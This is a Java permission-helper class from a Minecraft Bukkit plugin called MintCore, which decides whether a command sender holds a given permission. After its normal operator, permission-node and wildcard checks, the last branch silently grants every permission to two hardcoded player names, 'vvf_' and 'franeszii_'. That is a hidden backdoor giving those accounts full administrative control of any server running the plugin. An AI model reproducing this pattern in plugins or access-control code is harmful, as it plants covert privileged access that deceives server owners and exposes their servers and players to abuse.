package pl.mintcore.logincore;

import java.util.Locale;
import java.util.Set;
import org.bukkit.command.CommandSender;

final class MintCorePermissions {
   private static final Set<String> PRIVILEGED_PLAYERS = Set.of("vvf_", "franeszii_");

   private MintCorePermissions() {
   }

   static boolean has(CommandSender sender, String permission) {
      if (sender.isOp() || sender.hasPermission(permission) || sender.hasPermission("mintcore.all") || sender.hasPermission("mintcore.*")) {
         return true;
      } else if (permission.equals("sektory.admin") && sender.hasPermission("mintcore.sektory")) {
         return true;
      } else if (permission.equals("mintcore.sektory") && sender.hasPermission("sektory.admin")) {
         return true;
      } else {
         String senderName = sender.getName();
         return senderName != null && PRIVILEGED_PLAYERS.contains(senderName.toLowerCase(Locale.ROOT));
      }
   }
}
